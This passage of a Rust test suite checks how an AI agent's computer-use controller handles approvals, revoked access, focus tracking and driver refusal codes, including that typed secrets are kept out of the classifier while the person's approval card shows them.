    assert_eq!(err, BOT_COMPUTER_USE_REVOKED_REASON);
    let not_approved = h.controller.execute("bot-click", &click, None).await.unwrap_err();
    assert!(not_approved.to_string().contains("not approved"), "{not_approved}");
    assert!(!h.session.calls().iter().any(|c| c.name == "click"));
    assert_eq!(revoked.load(Ordering::SeqCst), 1);

    let obs_err = bot_computer_use_approval(
        Arc::clone(&h.controller),
        "bot-list".to_owned(),
        json!({ "action": "list_apps" }),
        None,
        access,
    )
    .await
    .err()
    .unwrap();
    assert_eq!(obs_err, BOT_COMPUTER_USE_REVOKED_REASON);
    assert_eq!(revoked.load(Ordering::SeqCst), 2);
    h.controller.close().await;
}

/// ts: a Bot's approval names the element an action touches by role and label, never its value
#[tokio::test]
async fn a_bots_approval_names_the_element_an_action_touches_by_role_and_label_never_its_value() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| form_elements());
    capture(&h.controller, "som").await;
    let access: Arc<dyn BotComputerUseAccess> =
        Arc::new(MockBotAccess { granted: Arc::new(AtomicBool::new(true)), revoked: Arc::new(AtomicUsize::new(0)) });
    let set_card = json!({ "action": "set_value", "element": 2, "value": "5555 5555 5555 4444" });
    let card_element =
        ComputerUseApprovalElement { role: Some("AXTextField".to_owned()), label: Some("Card number".to_owned()) };
    let descriptor = h.controller.approval_for(&set_card, None).await.unwrap().unwrap();
    assert_eq!(descriptor.element, Some(card_element.clone()));
    assert_eq!(descriptor.secure_field_in_capture, Some(true));

    let live = bot_computer_use_approval(
        Arc::clone(&h.controller),
        "set-card".to_owned(),
        set_card,
        None,
        Arc::clone(&access),
    )
    .await
    .unwrap();
    let act = live.action.unwrap();
    assert_eq!(
        act,
        BotClassifiableComputerUseAction {
            surface: "computer_use".to_owned(),
            action: "set_value".to_owned(),
            app: Some("Safari".to_owned()),
            window_title: Some("Example".to_owned()),
            element: Some(card_element),
            focused_element: None,
            secure_field_in_capture: Some(true),
            menu_path: None,
            keys: None,
        }
    );
    // Neither the value on screen nor the value being set reaches the classifier.
    let json_str = serde_json::to_string(&act).unwrap();
    assert!(!json_str.contains("4242"));
    assert!(!json_str.contains("5555"));

    // A pixel click names the innermost element under it.
    let pay_by_pixel = json!({ "action": "click", "coordinate": [230, 90] });
    assert_eq!(
        h.controller.approval_for(&pay_by_pixel, None).await.unwrap().unwrap().element,
        Some(ComputerUseApprovalElement { role: Some("AXButton".to_owned()), label: Some("Pay now".to_owned()) })
    );
    // A menu names its path.
    let menu = json!({ "action": "menu", "menu_path": ["File", "Print…"] });
    assert_eq!(
        h.controller.approval_for(&menu, None).await.unwrap().unwrap().menu_path,
        Some(vec!["File".to_owned(), "Print…".to_owned()])
    );
    // Observations need no approval and are not classified.

    let obs = bot_computer_use_approval(
        Arc::clone(&h.controller),
        "list".to_owned(),
        json!({ "action": "list_apps" }),
        None,
        access,
    )
    .await
    .unwrap();
    assert!(obs.approval.is_none());
    assert!(obs.action.is_none());
    h.controller.close().await;
}

/// ts: typing carries the field an earlier click focused, since every action clears the capture
#[tokio::test]
async fn typing_carries_the_field_an_earlier_click_focused_since_every_action_clears_the_capture() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|_| form_elements());
    capture(&h.controller, "som").await;
    approved(&h.controller, "focus-pw", &json!({ "action": "click", "element": 1 })).await.unwrap();
    let access: Arc<dyn BotComputerUseAccess> =
        Arc::new(MockBotAccess { granted: Arc::new(AtomicBool::new(true)), revoked: Arc::new(AtomicUsize::new(0)) });
    let type_pw = json!({ "action": "type", "text": "correct horse battery staple" });
    let typed = bot_computer_use_approval(Arc::clone(&h.controller), "type".to_owned(), type_pw.clone(), None, access)
        .await
        .unwrap();
    let act = typed.action.unwrap();
    let password =
        ComputerUseApprovalElement { role: Some("AXSecureTextField".to_owned()), label: Some("Password".to_owned()) };
    assert_eq!(
        act,
        BotClassifiableComputerUseAction {
            surface: "computer_use".to_owned(),
            action: "type".to_owned(),
            app: Some("Safari".to_owned()),
            window_title: Some("Example".to_owned()),
            element: None,
            focused_element: Some(password.clone()),
            secure_field_in_capture: Some(true),
            menu_path: None,
            keys: None,
        }
    );
    assert!(!serde_json::to_string(&act).unwrap().contains("horse"));
    // The card still asks the person with exactly what will be typed.
    assert!(typed.approval.unwrap().summary.contains("correct horse battery staple"));

    // Typing one character keeps focus; Tab moves it somewhere Aiden can't see.
    approved(&h.controller, "k1", &json!({ "action": "key", "keys": "a" })).await.unwrap();
    assert_eq!(h.controller.approval_for(&type_pw, None).await.unwrap().unwrap().focused_element, Some(password));
    approved(&h.controller, "k2", &json!({ "action": "key", "keys": "tab" })).await.unwrap();
    assert!(h.controller.approval_for(&type_pw, None).await.unwrap().unwrap().focused_element.is_none());

    // A pixel click focuses the field under it.
    capture(&h.controller, "som").await;
    approved(&h.controller, "focus-card", &json!({ "action": "click", "coordinate": [200, 30] })).await.unwrap();
    assert_eq!(
        h.controller.approval_for(&type_pw, None).await.unwrap().unwrap().focused_element,
        Some(ComputerUseApprovalElement {
            role: Some("AXTextField".to_owned()),
            label: Some("Card number".to_owned())
        })
    );
    h.controller.close().await;
}

/// ts: what a window's capture showed doesn't follow the Bot to another window
#[tokio::test]
async fn what_a_windows_capture_showed_doesnt_follow_the_bot_to_another_window() {
    let h = harness(true, 0);
    h.session.driver.lock().unwrap().elements_fn = Arc::new(|win| {
        if win.as_object().and_then(|o| o.get("app_name")).and_then(Value::as_str) == Some("Safari") {
            form_elements()
        } else {
            vec![
                json!({ "role": "AXButton", "label": "Open", "frame": { "x": 10, "y": 10, "w": 40, "h": 20 }, "depth": 1 }),
            ]
        }
    });
    capture(&h.controller, "som").await;
    approved(&h.controller, "focus-pw", &json!({ "action": "click", "element": 1 })).await.unwrap();
    h.controller
        .execute("other", &json!({ "action": "capture", "mode": "som", "pid": 99, "window_id": 9 }), None)
        .await
        .unwrap();
    let desc = h.controller.approval_for(&json!({ "action": "type", "text": "x" }), None).await.unwrap().unwrap();
    assert!(desc.focused_element.is_none());
    assert!(desc.secure_field_in_capture.is_none());
    capture(&h.controller, "som").await;
    let back = h.controller.approval_for(&json!({ "action": "type", "text": "x" }), None).await.unwrap().unwrap();
    assert_eq!(back.secure_field_in_capture, Some(true));
    assert!(back.focused_element.is_none());
    h.controller.close().await;
}

async fn refuse_after_capture(
    code: &str,
    tool: &str,
    args: &Value,
) -> (Harness, aiden_computer_use::controller::ControllerError) {
    let h = harness(false, 0);
    capture(&h.controller, "ax").await;
    let code_s = code.to_owned();
    let tool_s = tool.to_owned();
    h.session.set_sync_handler(
        move |name, a, driver| {
            if name == tool_s { refused_action(&code_s) } else { driver.call(name, a) }
        },
    );
    let app = h.controller.approval_for(args, None).await.unwrap().unwrap();
    h.controller.authorize(code, args, &app).unwrap();
    let err = h.controller.execute(code, args, None).await.unwrap_err();
    (h, err)
}

/// ts: write_not_applied invalidates the capture and asks for another route
#[tokio::test]
async fn write_not_applied_invalidates_the_capture_and_asks_for_another_route() {
    let (h, err) = refuse_after_capture(
        "write_not_applied",
        "set_value",
        &json!({ "action": "set_value", "element": 1, "value": "Blue" }),
    )
    .await;
    assert_eq!(err.code(), Some("write_not_applied"));
    assert!(
        err.to_string().starts_with(
            "cua-driver read the control back and the value did not change. Capture the window again and choose another route (an element click or the key action) instead of repeating set_value."
        ),
        "{err}"
    );
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(!capture_still_usable(&h.controller).await);
    h.controller.close().await;
}

/// ts: ${code} reports that nothing was sent and keeps the capture
#[tokio::test]
async fn focus_unconfirmed_codes_report_nothing_sent_and_keep_capture() {
    for code in ["window_not_key", "target_focus_unconfirmed"] {
        let (h, err) = refuse_after_capture(code, "type_text", &json!({ "action": "type", "text": "hi" })).await;
        assert_eq!(err.code(), Some("focus_unconfirmed"));
        assert!(
            err.to_string().starts_with(
                "The target did not have keyboard focus, so nothing was sent. Click the element first or capture again."
            ),
            "{err}"
        );
        assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
        assert!(capture_still_usable(&h.controller).await);
        h.controller.close().await;
    }
}

/// ts: ${code} is reported as unfinished macOS setup
#[tokio::test]
async fn setup_codes_are_reported_as_unfinished_macos_setup() {
    for code in ["windowserver_connection_invalid", "permission_required", "direct_capture_consent_required"] {
        let (h, err) = refuse_after_capture(code, "type_text", &json!({ "action": "type", "text": "hi" })).await;
        assert_eq!(err.code(), Some("permission_required"));
        assert!(err.to_string().contains(COMPUTER_USE_SETUP_REASON));
        assert!(err.to_string().contains(code));
        h.controller.close().await;
    }
}

/// Second TS loop sharing the same template title as line 1429 (`computer-use-tool.test.ts:2148`).
#[tokio::test]
async fn coordinate_scope_codes_drop_the_active_target_and_ask_to_recapture() {
    for code in ["desktop_coordinate_scope_required", "element_bounds_unavailable"] {
        let (h, err) = refuse_after_capture(code, "type_text", &json!({ "action": "type", "text": "hi" })).await;
        assert_eq!(err.code(), Some("target_unavailable"));
        assert!(err.to_string().contains("list_windows"));
        assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
        assert!(
            h.controller
                .approval_for(&json!({ "action": "type", "text": "hi" }), None)
                .await
                .unwrap_err()
                .to_string()
                .contains("No active window")
        );
        h.controller.close().await;
    }
}

/// ts: foreground_partial_unknown is an unknown execution that invalidates the capture
#[tokio::test]
async fn foreground_partial_unknown_is_an_unknown_execution_that_invalidates_the_capture() {
    let (h, err) =
        refuse_after_capture("foreground_partial_unknown", "type_text", &json!({ "action": "type", "text": "hello" }))
            .await;
    assert_eq!(err.code(), Some("execution_unknown"));
    assert!(err.to_string().contains("may already have taken effect"));
    assert!(err.to_string().contains("never repeat"));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(!capture_still_usable(&h.controller).await);
    h.controller.close().await;
}

/// ts: electron_main_process_unavailable asks for an approved foreground retry
#[tokio::test]
async fn electron_main_process_unavailable_asks_for_an_approved_foreground_retry() {
    let (h, err) = refuse_after_capture(
        "electron_main_process_unavailable",
        "type_text",
        &json!({ "action": "type", "text": "hi" }),
    )
    .await;
    assert_eq!(err.code(), Some("foreground_required"));
    assert!(err.to_string().contains("delivery_mode \"foreground\""));
    assert_eq!(h.controller.lifecycle_state(), ControllerLifecycleState::Ready);
    assert!(capture_still_usable(&h.controller).await);
    h.controller.close().await;
}
